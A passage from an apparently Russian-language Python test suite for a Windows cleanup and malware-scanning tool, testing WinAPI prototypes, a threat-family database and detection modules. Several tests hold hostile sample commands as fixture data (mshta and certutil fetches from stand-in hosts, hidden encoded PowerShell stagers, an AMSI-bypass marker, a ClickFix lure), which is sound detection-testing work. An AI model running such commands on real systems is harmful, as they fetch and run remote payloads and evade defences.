    Linux-проверка тестов проходила и не видела бага, а на Windows
    (Python 3.10) импорт падал SyntaxError ещё до старта гейта, и BUILD.py
    сообщал «жёсткий сбой без сводки». Здесь каждый .py проекта (кроме
    артефактов сборки и исторического бэкапа) проверяется на ЛЮБОМ
    интерпретаторе: (а) компиляция текущим Python; (б) скан PEP-701-конструкций
    внутри {...}-выражений f-string: обратный слэш, комментарий, перенос
    строки, вложенный литерал с теми же кавычками.
    """
    import ast

    skip = {'__pycache__', 'build_stage', 'build_nuitka', 'dist_protected', '_backup_377'}

    def scan(seg, rel, lineno):
        """PEP-701-конструкции внутри {...}-выражений одного f-string."""
        out = []
        i, n = 0, len(seg)
        while i < n and seg[i].lower() in 'rbfu':
            i += 1
        if i >= n or seg[i] not in ('"', "'"):
            return out
        quote = seg[i]
        triple = seg[i:i + 3] == quote * 3
        i += 3 if triple else 1
        depth, instr = 0, None
        while i < n:
            c = seg[i]
            if instr is not None:
                if c == '\\':
                    out.append(f'{rel}:{lineno}: обратный слэш внутри выражения f-string (только 3.12+)')
                    i += 2
                    continue
                if c == instr:
                    instr = None
                i += 1
                continue
            if depth > 0:
                if c in ('"', "'"):
                    if c == quote:
                        out.append(f'{rel}:{lineno}: те же кавычки внутри выражения f-string (3.12+)')
                    instr = c
                elif c == '\\':
                    out.append(f'{rel}:{lineno}: обратный слэш внутри выражения f-string (только 3.12+)')
                    i += 2
                    continue
                elif c == '#':
                    out.append(f'{rel}:{lineno}: комментарий внутри выражения f-string (3.12+)')
                elif c == '\n' and not triple:
                    out.append(f'{rel}:{lineno}: перенос строки внутри выражения f-string (3.12+)')
                elif c in '([{':
                    depth += 1
                elif c in ')]}':
                    depth -= 1
            else:
                if c == '{':
                    if seg[i + 1:i + 2] == '{':
                        i += 2
                        continue
                    depth, instr = 1, None
                elif c == '}':
                    if seg[i + 1:i + 2] == '}':
                        i += 2
                        continue
                elif c == quote and (not triple or seg[i:i + 3] == quote * 3):
                    break
            i += 1
        return out

    problems, checked = [], 0
    for base, dirs, files in os.walk(HERE):
        dirs[:] = sorted(d for d in dirs if d not in skip)
        for name in sorted(files):
            if not name.endswith('.py'):
                continue
            path = os.path.join(base, name)
            rel = os.path.relpath(path, HERE)
            with open(path, encoding='utf-8-sig', errors='replace') as f:
                src = f.read()
            try:
                tree = ast.parse(src)
            except SyntaxError as e:
                problems.append(f'{rel}:{e.lineno}: SyntaxError: {e.msg}')
                continue
            checked += 1
            for node in ast.walk(tree):
                if isinstance(node, ast.JoinedStr):
                    seg = ast.get_source_segment(src, node, padded=True)
                    if seg:
                        problems += scan(seg, rel, node.lineno)
    assert not problems, (
        f'конструкции, нелегальные в Python 3.10 ({len(problems)} шт. в '
        f'{checked} файлах) — именно так в 3.8.1 уезжала сборка:\n  '
        + '\n  '.join(problems))


@test
def t_win32_proto_arity():
    """Статический контракт арности WinAPI: прототипы против настоящих сигнатур.

    Регрессия v3.8.3 — класс багов, невидимый на Linux-проверке: вне
    Windows NT-ветки с ctypes не выполняются, а разошедшийся прототип
    всплывает только на настоящей Windows — TypeError или молча
    съехавшие аргументы:
      - core/acl.py: GetNamedSecurityInfoW был объявлен с 9 аргументами
        вместо 8 — TypeError «takes 9 arguments (8 given)» ронял сборку;
      - GetExtendedTcp/UdpTable вызывались с 5 вместо 6 — аргументы
        съезжали на слот (ulAf получал класс таблицы), API возвращал
        ошибку 87, и сетевые таблицы молча были пустыми;
      - CryptQueryObject был объявлен с 12 вместо 11 — вызов trust.py
        был сдвинут на один слот. Тест сканирует ИСХОДНИКИ проекта
    (ast) и сверяет каждый «Func.argtypes = [...]» и _proto(dll,
    'Func', ..., [...]) с эталонной таблицей настоящих арностей
    Windows API (по заголовкам mingw-w64 SDK). Работает на любой
    платформе — именно то, чего не хватало Linux-проверке.
    """
    import ast

    # Настоящие арности Windows API (mingw-w64 SDK). Собственные экспорты
    # native-DLL проекта — не Windows API: см. OWN_NATIVE.
    W32_ARITY = {
        # kernel32 / psapi / ntdll
        'OpenProcess': 3, 'CloseHandle': 1, 'GetCurrentProcess': 0,
        'OpenProcessToken': 3, 'QueryFullProcessImageNameW': 4, 'GetProcessTimes': 5,
        'GetPriorityClass': 1, 'SetPriorityClass': 2, 'TerminateProcess': 2,
        'CreateToolhelp32Snapshot': 2, 'Process32FirstW': 2, 'Process32NextW': 2,
        # v3.8.8: анти-тампер — собственные модули процесса и отладчики
        'Module32FirstW': 2, 'Module32NextW': 2, 'CheckRemoteDebuggerPresent': 2,
        # v3.8.9: первый запуск — канонизация путей и защита флешки
        'GetLongPathNameW': 3, 'GetModuleFileNameW': 3, 'SetFileAttributesW': 2,
        'CreateHardLinkW': 3, 'AllocateAndInitializeSid': 11, 'GetLogicalDriveStringsW': 2,
        'GetDriveTypeW': 1, 'GetVolumeInformationW': 8, 'LocalFree': 1,
        'GetFileAttributesW': 1, 'GetNativeSystemInfo': 1, 'GlobalMemoryStatusEx': 1,
        'GetTokenInformation': 5, 'ConvertStringSidToSidW': 2, 'IsWow64Process': 2,
        'FindFirstStreamW': 4, 'FindNextStreamW': 2, 'FindClose': 1,
        'GetProcessMemoryInfo': 3, 'EmptyWorkingSet': 1,
        'NtSuspendProcess': 1, 'NtResumeProcess': 1, 'NtSetSystemInformation': 3,
        # user32 / shell32
        'GetSystemMetrics': 1, 'IsUserAnAdmin': 0, 'ShellExecuteW': 6,
        'SHEmptyRecycleBinW': 3,
        # advapi32
        'RegOpenKeyExW': 5, 'RegCreateKeyExW': 9, 'RegCloseKey': 1,
        'RegQueryValueExW': 6, 'RegSetValueExW': 6, 'RegEnumKeyExW': 8,
        'RegEnumValueW': 8, 'RegDeleteValueW': 2, 'RegDeleteKeyExW': 4,
        'OpenSCManagerW': 3, 'OpenServiceW': 3, 'CloseServiceHandle': 1,
        'EnumServicesStatusExW': 10, 'QueryServiceConfigW': 4, 'QueryServiceStatus': 2,
        'ControlService': 3, 'StartServiceW': 3, 'DeleteService': 1,
        'ChangeServiceConfigW': 11, 'LookupPrivilegeValueW': 3, 'AdjustTokenPrivileges': 6,
        'SetNamedSecurityInfoW': 7, 'GetNamedSecurityInfoW': 8, 'FreeSid': 1,
        'SetEntriesInAclW': 4, 'GetAclInformation': 4,
        # wintrust / crypt32
        'WinVerifyTrust': 3, 'CertGetNameStringW': 6, 'CertFreeCertificateContext': 1,
        'CryptQueryObject': 11, 'CertCloseStore': 2, 'CryptMsgGetParam': 5,
        'CryptMsgClose': 1, 'CertFindCertificateInStore': 6,
        'CertOpenSystemStoreW': 2, 'CertEnumCertificatesInStore': 2,
        'CryptProtectData': 7, 'CryptUnprotectData': 7,
        # ole32 / oleaut32
        'CoInitializeEx': 2, 'CoCreateInstance': 5, 'CoGetObject': 4,
        'CLSIDFromProgID': 2, 'SysAllocString': 1, 'SysFreeString': 1,
        # srclient / iphlpapi / netapi32
        'SRSetRestorePointW': 2,
        'GetExtendedTcpTable': 6, 'GetExtendedUdpTable': 6,
        'NetUserEnum': 8, 'NetApiBufferFree': 1,
    }
    # экспорты собственного native-DLL проекта — не Windows API
    OWN_NATIVE = {'dc_dir_size', 'dc_delete_tree'}

    def decls_of(src, rel):
        """Найти объявления прототипов: Func.argtypes=[...] и _proto(...)."""
        out = []
        tree = ast.parse(src)
        for node in ast.walk(tree):
            if isinstance(node, ast.Assign):
                value = node.value
                if not isinstance(value, (ast.List, ast.Tuple)):
                    continue
                for t in node.targets:
                    if (isinstance(t, ast.Attribute) and t.attr == 'argtypes'
                            and isinstance(t.value, ast.Attribute)):
                        out.append((t.value.attr, len(value.elts), rel, node.lineno))
            elif (isinstance(node, ast.Call) and isinstance(node.func, ast.Name)
                    and node.func.id == '_proto' and len(node.args) == 4
                    and isinstance(node.args[1], ast.Constant)
                    and isinstance(node.args[3], (ast.List, ast.Tuple))):
                out.append((node.args[1].value, len(node.args[3].elts), rel, node.lineno))
        return out

    skip = {'__pycache__', 'build_stage', 'build_nuitka', 'dist_protected', '_backup_377'}
    problems, found = [], 0
    for base, dirs, files in os.walk(HERE):
        dirs[:] = sorted(d for d in dirs if d not in skip)
        for name in sorted(files):
            if not name.endswith('.py'):
                continue
            path = os.path.join(base, name)
            rel = os.path.relpath(path, HERE)
            with open(path, encoding='utf-8-sig', errors='replace') as f:
                src = f.read()
            try:
                decls = decls_of(src, rel)
            except SyntaxError as e:
                problems.append(f'{rel}:{e.lineno}: SyntaxError: {e.msg}')
                continue
            for fname, count, rel_, ln in decls:
                found += 1
                if fname in OWN_NATIVE:
                    continue
                want = W32_ARITY.get(fname)
                if want is None:
                    problems.append(f'{rel_}:{ln}: {fname} нет в таблице арности '
                                    '(добавьте настоящую сигнатуру или OWN_NATIVE)')
                elif count != want:
                    problems.append(f'{rel_}:{ln}: {fname} объявлен с {count} аргументами, '
                                    f'у настоящего API — {want}')
    assert found >= 40, f'сканер прототипов нашёл всего {found} объявлений'
    assert not problems, (
        f'прототипы WinAPI разошлись с настоящими сигнатурами '
        f'({len(problems)} шт. в {found} объявлениях):\n  '
        + '\n  '.join(problems))


@test
def t_threatdb_families():
    """База угроз threatdb (v3.8.7): состав семейств и чистые функции.

    120 семейств покрывают все категории ТЗ (RAT, стилеры, клипперы,
    загрузчики, банкинг, вымогатели, майнеры, руткиты, C2); матчинг
    возвращает доказательства с весами; LOLBin/BYOVD/RMM/ClickFix-наборы
    отвечают на синтетике.
    """
    from core import threatdb

    assert len(threatdb.FAMILIES) == 120, len(threatdb.FAMILIES)
    assert len(set(threatdb.iter_families())) == len(threatdb.FAMILIES)
    must = ('xworm', 'asyncrat', 'remcos', 'agenttesla', 'warzone', 'njrat', 'nanocore',
            'dcrat', 'quasar', 'darkgate', 'sectoprat', 'valleyrat', 'netsupport',
            'lummac2', 'redline', 'vidar', 'raccoon', 'stealc', 'rhadamanthys',
            'metasteler', 'risepro', 'mysticstealer', 'aurorastealer', 'meduza', 'danabot',
            'phemedrone', 'whitesnake', 'exelastealer', 'titanstealer', 'blankgrabber',
            'legionstealer', 'prynt', 'strelastealer', 'masslogger', 'laplas', 'venomclipper',
            'emotet', 'qakbot', 'icedid', 'pikabot', 'latrodectus', 'smokeloader',
            'gootloader', 'hijackloader', 'systembc', 'socgholish', 'trickbot', 'bumblebee',
            'amadey', 'privateloader', 'matanbuchus', 'guloader', 'purecrypter', 'batloader',
            'raspberryrobin', 'gamaredon', 'tofsee', 'cutwail', 'dridex', 'ursnif', 'zloader',
            'formbook', 'xloader', 'grandoreiro', 'mekotio', 'mispadu', 'casbaneiro',
            'lockbit', 'qilin', 'ransomhub', 'akira', 'playransom', 'cl0p', 'medusaransom',
            'blackbasta', 'bianlian', 'rhysida', 'eightbase', 'cactusransom', 'dragonforce',
            'fogransom', 'babuk', 'blacksuit', 'hunters', 'eldoradoransom', 'incransom',
            'knight', 'cicada3301', 'lynx', 'meow', 'braincipher', 'embargo',
            'xmrig', 'silentcryptominer', 'coinminer', 'r77', 'necurs', 'blacklotus',
            'bootkitty', 'cosmicstrand', 'trickboot', 'mosaicregressor',
            'cobaltstrike', 'sliver', 'havoc', 'mythic', 'bruteratel')
    for key in must:
        assert key in threatdb.FAMILIES, key
        assert threatdb.FAMILIES[key]['cat'] in threatdb.CATEGORIES, key
    assert threatdb.by_category('rootkit') == ['r77', 'necurs', 'blacklotus', 'bootkitty',
                                               'cosmicstrand', 'trickboot', 'mosaicregressor']
    # матчинг файлов: имя + каталог = 2 доказательства; чистый файл — пусто
    hits = threatdb.match_file('AsyncRAT.exe', r'C:\Users\u\AppData\Roaming\AsyncRAT')
    assert set(hits) == {'asyncrat'}
    assert sum(w for _t, _mk, w in hits['asyncrat']) == 2
    assert threatdb.match_file('отчёт.docx', r'C:\Users\u\Documents') == {}
    # содержимое: семейный маркер, C2, AMSI
    kinds = [(k, f) for k, _l, _m, _w, f in
             threatdb.content_matches('config: XWorm v3.1 '
                                      'https://discord.com/api/webhooks/123456/abcdefabcdefabcdefabcdef')]
    assert ('marker', 'xworm') in kinds and any(k == 'c2' for k, _f in kinds)
    assert any(k == 'amsi' for k, _l, _m, _w, _f in
               threatdb.content_matches('[Ref].Assembly... AmsiUtils amsiInitFailed'))
    # LOLBins в командах автозапуска
    assert threatdb.lolbin_matches('mshta.exe http://bad.example/a.hta')
    assert threatdb.lolbin_matches('certutil -urlcache -f http://x/p.exe p.exe')
    assert not threatdb.lolbin_matches('notepad.exe C:\\docs\\file.txt')
    hit, why = threatdb.encoded_ps('powershell -w hidden -nop -enc AAAA')
    assert hit and 'encoded' in why and 'скрытое окно' in why
    # BYOVD + RMM + ClickFix
    assert 'rtcore64.sys' in threatdb.VULN_DRIVERS and 'dbutil_2_3.sys' in threatdb.VULN_DRIVERS
    assert threatdb.rmm_match('AnyDesk.exe') is not None
    assert threatdb.rmm_match('update.exe', r'C:\Users\u\.ngrok2') is not None
    groups, marks = threatdb.clickfix_score(
        'Нажмите Win+R, затем Ctrl+V и Enter; powershell -encodedcommand AAAA')
    assert groups == 3 and len(marks) == 3


@test
def t_threatsig_module():
    """M90 сигнатуры семейств: фикстура семейства + RMM-контекст (герметично).

    Базовая подменённая система чиста для M90; каталог AsyncRAT с
    AsyncRAT.exe даёт 2 доказательства (имя+каталог) → уверенность
    «средняя», action report; портативный AnyDesk.exe в Temp — RMM-находка
    с вердиктом по контексту установки (только report).
    """
    import core.consts as _consts
    from modules import get_mod
    from modules import threatsig as m90

    mod = get_mod('M90')
    assert mod is not None and mod['level'] == 2 and mod['admin'] is False
    assert mod['scan'] is m90.scan_threat_signatures
    tmp = tempfile.mkdtemp(prefix='dc_m90_')
    try:
        app = make_app(tmp)
        with _fake_system(app) as fs:
            assert m90.scan_threat_signatures(app) == []
            fam_dir = os.path.join(fs.fx['profile'], 'AppData', 'Roaming', 'AsyncRAT')
            os.makedirs(fam_dir, exist_ok=True)
            with open(os.path.join(fam_dir, 'AsyncRAT.exe'), 'wb') as f:
                f.write(b'MZ' + b'\x00' * 64)
            rmm_exe = os.path.join(fs.fx['profile'], 'AppData', 'Local', 'Temp', 'AnyDesk.exe')
            with open(rmm_exe, 'wb') as f:
                f.write(b'MZ' + b'\x00' * 64)
            findings = m90.scan_threat_signatures(app)
            assert len(findings) == 2, [f.detail for f in findings]
            fam = [f for f in findings if f.kind == 'threat'][0]
            assert fam.extra['family'] == 'asyncrat' and fam.risk == 'medium'
            assert fam.action == 'report' and fam.extra['confidence'] == 'средняя'
            assert any('имя файла' in e for e in fam.extra['evidence'])
            assert 'AsyncRAT' in fam.detail
            rmm = [f for f in findings if f.kind == 'rmm'][0]
            assert rmm.extra['tool'] == 'anydesk' and rmm.action == 'report'
            assert 'пользовательском каталоге' in rmm.detail
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_evasion_module():
    """M91 обход защит: LOLBin-автозапуск, BYOVD-служба, AMSI, ntdll.

    Подменённый реестр: RUN-значение с mshta+http (LOLBin-загрузка) и
    служба-драйвер на RTCore64.sys (BYOVD). Файлы: startup-скрипт с
    AMSI-обходом и копия ntdll.dll в Temp (unhooking). Все находки несут
    доказательства; карантин — только файловые артефакты.
    """
    import core.consts as _consts
    from modules import get_mod
    from modules import evasion as m91

    mod = get_mod('M91')
    assert mod is not None and mod['level'] == 2 and mod['admin'] is False
    assert mod['scan'] is m91.scan_evasion
    tmp = tempfile.mkdtemp(prefix='dc_m91_')
    try:
        app = make_app(tmp)
        with _fake_system(app) as fs:
            run_key = _consts.RUN_KEYS[0]
            fs.reg.key_values[run_key.lower()] = [
                ('Updater', 1, 'mshta.exe http://bad.example/a.hta')]
            svc = _consts.SERVICES_KEY + '\\BadDrv'
            fs.reg.subkeys.setdefault(_consts.SERVICES_KEY.lower(), []).append('BadDrv')
            fs.reg.values[(svc.lower(), 'type')] = 1
            fs.reg.values[(svc.lower(), 'imagepath')] = r'C:\Temp\RTCore64.sys'
            startup = os.path.join(fs.fx['profile'], 'AppData', 'Roaming', 'Microsoft', 'Windows',
                                   'Start Menu', 'Programs', 'Startup')
            os.makedirs(startup, exist_ok=True)
            with open(os.path.join(startup, 'upd.ps1'), 'w', encoding='utf-8') as f:
                f.write('[Ref].Assembly... AmsiUtils amsiInitFailed x\n')
            with open(os.path.join(fs.fx['profile'], 'AppData', 'Local', 'Temp', 'ntdll.dll'),
                      'wb') as f:
                f.write(b'MZ' + b'\x00' * 64)
            findings = m91.scan_evasion(app)
            assert any(f.kind == 'autostart' and 'mshta' in f.detail for f in findings)
            assert any(f.kind == 'svc' and 'BYOVD' in f.detail and 'RTCore64' in f.detail
                       for f in findings)
            assert any(f.kind == 'file' and 'AMSI' in f.detail and f.action == 'quarantine'
                       for f in findings)
            assert any(f.kind == 'file' and 'ntdll.dll' in f.target for f in findings)
            assert all(f.module == 'M91' for f in findings)
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_bootshield_module():
    """M92 буткиты/руткиты: Secure Boot, BCD, fileless, EFI, ограничения.

    Парсинг BCD — чистая функция на синтетике; на подменённой системе:
    выключенный Secure Boot, fileless-стейджер в автозапуске (комбинация
    encoded+скрытое окно), нестандартный EFI-загрузчик; пустой итог —
    честный отчёт об ограничениях (прошивка из ОС не проверяется).
    """
    import core.consts as _consts
    from modules import bootshield as m92
    from modules import get_mod

    mod = get_mod('M92')
    assert mod is not None and mod['level'] == 3 and mod['risk'] == 'high'
    assert mod['scan'] is m92.scan_boot_shield
    text = ('Windows Boot Manager\n...\n'
            'testsigning             Yes\n'
            'nointegritychecks       Yes\n'
            'hypervisorlaunchtype    Off\n'
            'recoveryenabled         Yes\n')
    flags = m92.parse_bcd_flags(text)
    assert ('testsigning', 'yes') in flags and ('nointegritychecks', 'yes') in flags
    assert ('hypervisorlaunchtype', 'off') in flags
    assert m92.parse_bcd_flags('recoveryenabled         Yes') == []
    tmp = tempfile.mkdtemp(prefix='dc_m92_')
    try:
        app = make_app(tmp)
        with _fake_system(app) as fs:
            orig_bcd = m92._bcd_text
            m92._bcd_text = lambda: ''
            try:
                base = m92.scan_boot_shield(app)
            finally:
                m92._bcd_text = orig_bcd
            assert len(base) == 1 and base[0].kind == 'report'
            assert 'ОГРАНИЧЕНИЕ' in base[0].detail and 'UEFI' in base[0].detail
            fs.reg.values[(m92.SECUREBOOT_KEY.lower(), 'uefisecurebootenabled')] = 0
            run_key = _consts.RUN_KEYS[0]
            fs.reg.key_values[run_key.lower()] = [
                ('Stager', 1, 'powershell -w hidden -nop -enc AAAABBBB')]
            efi_boot = os.path.join(fs.fx['sys_root'], 'EFI', 'Boot')
            os.makedirs(efi_boot, exist_ok=True)
            with open(os.path.join(efi_boot, 'bootx64.efi'), 'wb') as f:
                f.write(b'EFI' + b'\x00' * 32)
            with open(os.path.join(efi_boot, 'evilboot.efi'), 'wb') as f:
                f.write(b'EFI' + b'\x00' * 32)
            findings = m92.scan_boot_shield(app)
            assert any(f.target == 'Secure Boot' for f in findings)
            assert any(f.kind == 'autostart' and 'fileless' in f.detail for f in findings)
            assert any(f.kind == 'file' and 'evilboot' in f.detail for f in findings)
            assert all(f.action == 'report' for f in findings)
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


# --- 3.8.8: тесты новинок (hwbind / antitamper / M93 crossos / M94 asyncprobe) ---

@test
def t_hwbind_fingerprint():
    """Аппаратный отпечаток hwbind: состав, стабильность, обёртка.

    Отпечаток состоит из ровно четырёх стабильных компонентов, не
    меняется в рамках процесса, даёт 64 hex-символа идентификатора и
    чувствителен к изменению любого компонента (замена машины/диска).
    Обёртка XOR-PBKDF2 обратима только с правильной солью.
    """
    from core import hwbind
    fp = hwbind.fingerprint()
    assert set(fp) == {'machine', 'volume', 'cpu', 'mac'}, fp
    assert hwbind.fingerprint() == fp, 'отпечаток нестабилен в рамках процесса'
    fid = hwbind.fingerprint_id(fp)
    assert len(fid) == 64 and all(c in '0123456789abcdef' for c in fid), fid
    changed = dict(fp)
    changed['machine'] = (changed['machine'] or 'x') + '!'
    assert hwbind.fingerprint_id(changed) != fid, 'замена MachineGuid не меняет отпечаток'
    salt, mask = hwbind.wrap_expected(fid)
    assert hwbind.unwrap_expected(salt, mask) == fid, 'обёртка не обратилась'
    assert hwbind.unwrap_expected(salt, 'ab' * (len(mask) // 2)) != fid, \
        'чужая маска расшифровалась как своя'


@test
def t_hwbind_guard_dev_mode():
    """hwbind в исходниках: привязки нет — guard молча разрешает работу.

    check(): пустой ожидаемый отпечаток (исходники) — True; свой
    отпечаток — True; чужой — False. guard() без привязки возвращает
    None (режим разработки не блокируется).
    """
    from core import hwbind
    assert hwbind.expected_id() == '', 'исходники не должны нести привязку'
    assert hwbind.check('') is True
    assert hwbind.check(hwbind.fingerprint_id()) is True
    assert hwbind.check('0' * 64) is False, 'чужой отпечаток ошибочно принят'
    assert hwbind.guard() is None, 'guard без привязки должен разрешать работу'


@test
def t_antitamper_pure():
    """Анти-тампер: чистые разборы (TracerPid, maps, кандидаты инъекций).

    parse_tracer_pid различает «нет трассировщика» (0), «под отладкой»
    (>0) и «маркер не найден» (-1); parse_proc_maps берёт только пути
    отображённых файлов; suspect_modules флагует модули из user-катало-
    гов (TEMP) и пропускает системные и собственные.
    """
    from core import antitamper
    assert antitamper.parse_tracer_pid('Name:\tpython\nTracerPid:\t0\n') == 0
    assert antitamper.parse_tracer_pid('Name:\tpython\nTracerPid:\t7421\n') == 7421
    assert antitamper.parse_tracer_pid('Name:\tpython') == -1
    maps = ('7f0a00000000-7f0a0001000 r-xp 00000000 fd:01 11 '
            '/usr/lib/x86_64-linux-gnu/libc.so.6\n'
            '7f0b0000000-7f0b0002000 rw-p 00000000 00:00 0\n'
            '7f0c0000000-7f0c0003000 r-xp 00000000 fd:01 12 /usr/lib/py/libz.so\n')
    assert antitamper.parse_proc_maps(maps) == [
        '/usr/lib/py/libz.so', '/usr/lib/x86_64-linux-gnu/libc.so.6']
    tmp = tempfile.mkdtemp(prefix='dc_at_')
    try:
        own = os.path.join(tmp, 'dist')
        report = [('evil.dll', os.path.join(tmp, 'evil.dll')),
                  ('fine.so', '/usr/lib/fine.so'),
                  ('mine.pyd', os.path.join(own, 'mine.pyd'))]
        suspects = antitamper.suspect_modules(report, own)
        paths = [p for p, _why in suspects]
        assert os.path.join(tmp, 'evil.dll') in paths, suspects
        assert os.path.join(own, 'mine.pyd') not in paths, suspects
        assert '/usr/lib/fine.so' not in paths, suspects
    finally:
        shutil.rmtree(tmp, ignore_errors=True)
    # собственный процесс: отчёт модулей не падает, отладчика нет,
    # guard в исходниках молчит (полная сила — только в собранном exe)
    rep = antitamper.module_report()
    assert isinstance(rep, list)
    assert antitamper.debugger_present() is False
    assert antitamper.frozen_mode() is False
    assert antitamper.guard() is None


@test
def t_crossos_classify():
    """M93: классификация остатков чужих ОС и разборы Lxss/томов.

    .DS_Store/._AppleDouble — macOS; ext4.vhdx — WSL; .vmdk/.vdi —
    VM-образ; lost+found/.Trash-1000 — Linux; $RECYCLE.BIN — Windows;
    обычный файл не классифицируется. parse_lxss различает дистрибутивы
    WSL и игнорирует корневой ключ; parse_volumes отбирает только чужие
    (ext4/btrfs/xfs/swap) тома из вывода Get-Volume.
    """
    from modules import crossos
    assert crossos.classify_os_artifact('.DS_Store')[0] == 'macos'
    assert crossos.classify_os_artifact('._photo.jpg')[0] == 'macos'
    assert crossos.classify_os_artifact('ext4.vhdx')[0] == 'wsl'
    assert crossos.classify_os_artifact('win10.vmdk')[0] == 'vm'
    assert crossos.classify_os_artifact('box.vdi')[0] == 'vm'
    assert crossos.classify_os_artifact('disk.qcow2')[0] == 'vm'
    assert crossos.classify_os_artifact('lost+found')[0] == 'linux'
    assert crossos.classify_os_artifact('.Trash-1000')[0] == 'linux'
    assert crossos.classify_os_artifact('$RECYCLE.BIN')[0] == 'windows'
    assert crossos.classify_os_artifact('notes.txt') == ('', '')
    lxss = {'{g1}': {'DistributionName': 'Ubuntu', 'BasePath': 'C:\\WSL\\u1'},
            '{g2}': {'DistributionName': 'Debian', 'BasePath': 'C:\\WSL\\u2'},
            'Lxss': {'DefaultVersion': 2}}
    assert crossos.parse_lxss(lxss) == [('Debian', 'C:\\WSL\\u2'), ('Ubuntu', 'C:\\WSL\\u1')]
    vols = crossos.parse_volumes(
        '[{"DriveLetter":"D","FileSystemType":"ext4","Size":100},'
        '{"DriveLetter":"C","FileSystemType":"NTFS","Size":200},'
        '{"DriveLetter":"E","FileSystemType":"btrfs","Size":50}]')
    assert vols == [('D', 'ext4', 100), ('E', 'btrfs', 50)], vols
    assert crossos.parse_volumes('не json') == []


@test
def t_crossos_module_scan():
    """M93 герметично: подменённый корень профиля → находки всех типов.

    В подменённом user-корне лежат .DS_Store, ._AppleDouble (delete),
    win10.vmdk (report — VM-данные не трогаем), каталог .Trash-1000
    (report) и ext4.vhdx (report). Все находки — module M93.
    """
    import modules.crossos as crossos
    tmp = tempfile.mkdtemp(prefix='dc_m93_')
    try:
        with open(os.path.join(tmp, '.DS_Store'), 'wb') as f:
            f.write(b'ds')
        with open(os.path.join(tmp, '._photo.jpg'), 'wb') as f:
            f.write(b'ap')
        with open(os.path.join(tmp, 'win10.vmdk'), 'wb') as f:
            f.write(b'vmdk')
        os.makedirs(os.path.join(tmp, '.Trash-1000'))
        with open(os.path.join(tmp, 'ext4.vhdx'), 'wb') as f:
            f.write(b'vhdx')
        app = make_app(tmp)
        real_roots = crossos._user_roots
        crossos._user_roots = lambda a: [tmp]
        try:
            out = crossos.scan_cross_os(app)
        finally:
            crossos._user_roots = real_roots
        assert all(f.module == 'M93' for f in out), out
        targets = {f.target for f in out}
        assert os.path.join(tmp, '.DS_Store') in targets, targets
        assert os.path.join(tmp, '._photo.jpg') in targets, targets
        assert os.path.join(tmp, 'win10.vmdk') in targets, targets
        assert os.path.join(tmp, '.Trash-1000') in targets, targets
        assert os.path.join(tmp, 'ext4.vhdx') in targets, targets
        by_target = {f.target: f for f in out}
        assert by_target[os.path.join(tmp, '.DS_Store')].action == 'delete'
        assert by_target[os.path.join(tmp, 'win10.vmdk')].action == 'report'
        assert by_target[os.path.join(tmp, 'ext4.vhdx')].action == 'report'
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_asyncprobe_parsers():
    """M94: чистые разборы ответов открытых баз и вывода netstat.

    parse_mb_response: известный образец даёт семейство и теги;
    no_result/illegal/чужой тип — неизвестен. parse_tf_response: совпа-
    дение IOC — (ioc, семейство, доверие). netstat_foreign_ips берёт
    только внешние адреса ESTABLISHED-соединений (локальные/приватные
    диапазоны исключаются, UDP-строки игнорируются).
    """
    import modules.asyncprobe as ap
    known = {'query_status': 'ok',
             'data': [{'sha256_hash': 'a' * 64, 'malware_family': 'win.agenttesla',
                       'tags': ['exe', 'agenttesla']}]}
    assert ap.parse_mb_response(known) == (True, 'win.agenttesla', ['exe', 'agenttesla'])
    assert ap.parse_mb_response({'query_status': 'no_result'}) == (False, '', [])
    assert ap.parse_mb_response({'query_status': 'illegal_query'}) == (False, '', [])
    assert ap.parse_mb_response({'query_status': 'ok', 'data': []}) == (False, '', [])
    assert ap.parse_mb_response('не словарь') == (False, '', [])
    tf = {'query_status': 'ok',
          'data': [{'ioc': '185.22.1.1', 'malware_printable': 'agenttesla', 'confidence_level': 75}]}
    assert ap.parse_tf_response(tf) == [('185.22.1.1', 'agenttesla', 75)]
    assert ap.parse_tf_response({'query_status': 'no_result'}) == []
    assert ap.parse_tf_response({'query_status': 'ok', 'data': {}}) == []
    net = ap.netstat_foreign_ips(
        '  TCP    192.168.1.5:51544     185.22.1.1:443     ESTABLISHED     4012\n'
        '  TCP    127.0.0.1:9000       127.0.0.1:8000      ESTABLISHED     4013\n'
        '  TCP    10.0.0.2:51545       172.16.4.4:443     ESTABLISHED     4014\n'
        '  UDP    0.0.0.0:5353         *:*                0\n'
        '  TCP    192.168.1.5:51546    8.8.8.8:53         ESTABLISHED     4015\n')
    assert net == {'185.22.1.1': '443', '8.8.8.8': '53'}, net


@test
def t_asyncprobe_plan_files():
    """M94: отбор кандидатов пробива — только исполняемые, свежие первыми.

    Из подменённого корня берутся .exe/.dll; .bin/.txt пропускаются;
    сортировка по mtime — свежие первыми.
    """
    import modules.asyncprobe as ap
    tmp = tempfile.mkdtemp(prefix='dc_m94p_')
    try:
        old = os.path.join(tmp, 'old.exe')
        new = os.path.join(tmp, 'new.dll')
        with open(old, 'wb') as f:
            f.write(b'MZ')
        with open(new, 'wb') as f:
            f.write(b'MZ')
        with open(os.path.join(tmp, 'data.bin'), 'wb') as f:
            f.write(b'x' * 10)
        with open(os.path.join(tmp, 'notes.txt'), 'wb') as f:
            f.write(b'n')
        os.utime(old, (1_000_000, 1_000_000))
        os.utime(new, (9_000_000, 9_000_000))
        cands = ap.plan_files([tmp], max_files=8)
        paths = [p for p, _sz in cands]
        assert paths == [new, old], paths
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_asyncprobe_local_server():
    """M94: асинхронный пробив против ЛОКАЛЬНОГО сервера (без сети).

    Эндпоинты модуля подменяются локальным http-сервером: известный хэш
    даёт known+семейство, неизвестный — not known; IOC даёт совпадение
    ThreatFox. Полный scan_async_probe на подменённых корнях и хэшах
    выдаёт находку высокого риска; без сети — единственная находка
    «офлайн». Пул воркеров работает параллельно (ThreadPoolExecutor).
    """
    import threading
    from http.server import BaseHTTPRequestHandler, HTTPServer
    import modules.asyncprobe as ap

    class Handler(BaseHTTPRequestHandler):
        def do_POST(self):
            n = int(self.headers.get('Content-Length', 0))
            body = self.rfile.read(n).decode('utf-8', 'replace')
            if 'search_ioc' in body:
                resp = {'query_status': 'ok',
                        'data': [{'ioc': '185.22.1.1', 'malware_printable': 'agenttesla',
                                  'confidence_level': 75}]}
            elif body.endswith('hash=' + 'e' * 64):
